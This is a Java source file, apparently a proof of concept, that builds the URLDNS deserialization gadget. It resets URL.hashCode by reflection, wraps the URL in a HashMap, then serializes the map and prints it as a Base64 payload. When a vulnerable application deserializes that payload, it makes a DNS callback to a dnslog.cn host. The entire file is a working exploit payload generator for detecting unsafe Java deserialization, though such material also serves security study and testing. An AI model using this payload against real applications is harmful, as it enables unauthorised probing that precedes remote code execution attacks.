package URLDNS;

import java.lang.reflect.Field;
import java.net.URL;
import java.util.HashMap;
import utils.Deserializer;
import utils.Serializer;
import org.apache.commons.codec.binary.Base64;


public class URLDNS {
    public static void URLDNS() throws Exception {
        String url="http://4chuk5.dnslog.cn";
        HashMap hashMap = new HashMap();
        URL u = new URL(url);
        //
        Field hashCode = URL.class.getDeclaredField("hashCode");
        hashCode.setAccessible(true);
        hashCode.set(u,123);
        hashMap.put(u,"any");
        hashCode.set(u,-1);

        byte[] serialize = Serializer.serialize(hashMap);
        String base64Encoded = Base64.encodeBase64String(serialize);
        System.out.println("Base64 Payload:\n" + base64Encoded);

        Object deserialize = Deserializer.deserialize(serialize);
        System.out.println(deserialize);
    }
    public static void main(String[] args) throws Exception {
        URLDNS();

    }
}
